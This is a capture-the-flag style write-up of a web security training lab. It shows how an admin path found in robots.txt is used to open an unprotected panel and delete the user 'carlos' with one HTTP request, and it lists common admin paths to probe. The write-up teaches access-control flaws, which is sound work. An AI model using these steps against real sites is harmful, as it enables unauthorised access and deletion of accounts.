# Unprotected admin functionality

**Platform:** PortSwigger Web Security Academy  
**Difficulty:** Apprentice  
**Date Completed:** 1 December 2026  
**Status:** Solved

---

## Lab Description

This lab has an unprotected admin panel.  
The goal is to delete the user `carlos`.

---

## Tools Used

- Burp Suite Community Edition (Proxy + HTTP history)
- Browser (View Source / robots.txt)

---

## Solution Steps

### 1. Discover the admin panel

Check `/robots.txt`:

```
User-agent: *
Disallow: /administrator-panel
```

The admin panel is located at:

```
/administrator-panel
```

### 2. Access the panel

Navigate to:

```
https://<lab-id>.web-security-academy.net/administrator-panel
```

You will see the list of users.

### 3. Delete carlos

Click the **Delete** link next to `carlos` or send the request manually:

```http
GET /administrator-panel/delete?username=carlos HTTP/2
```

The lab is solved.

---

## Why the Payload Works

The admin panel is not protected by any authentication or authorization checks.  
Anyone who knows (or discovers) the URL can access it and perform administrative actions.

`robots.txt` is a common place where developers accidentally reveal sensitive paths.

---

## Screenshots

### Lab solved

![Lab solved](01-lab-solved.png)

### robots.txt revealing the path

![robots.txt](02-robots-txt.png)

### Admin panel

![Admin panel](03-admin-panel.png)

### Deleting carlos

![Delete request](04-delete-carlos.png)

---

## Key Takeaways

- Always check `robots.txt`, `sitemap.xml`, and common admin paths (`/admin`, `/administrator`, `/admin-panel`, etc.).
- Unprotected admin functionality is a critical access control vulnerability.
- Sensitive paths should never be left publicly accessible.

---

## References

- [PortSwigger – Access control vulnerabilities](https://portswigger.net/web-security/access-control)
- [Lab link](https://portswigger.net/web-security/access-control/lab-unprotected-admin-functionality)
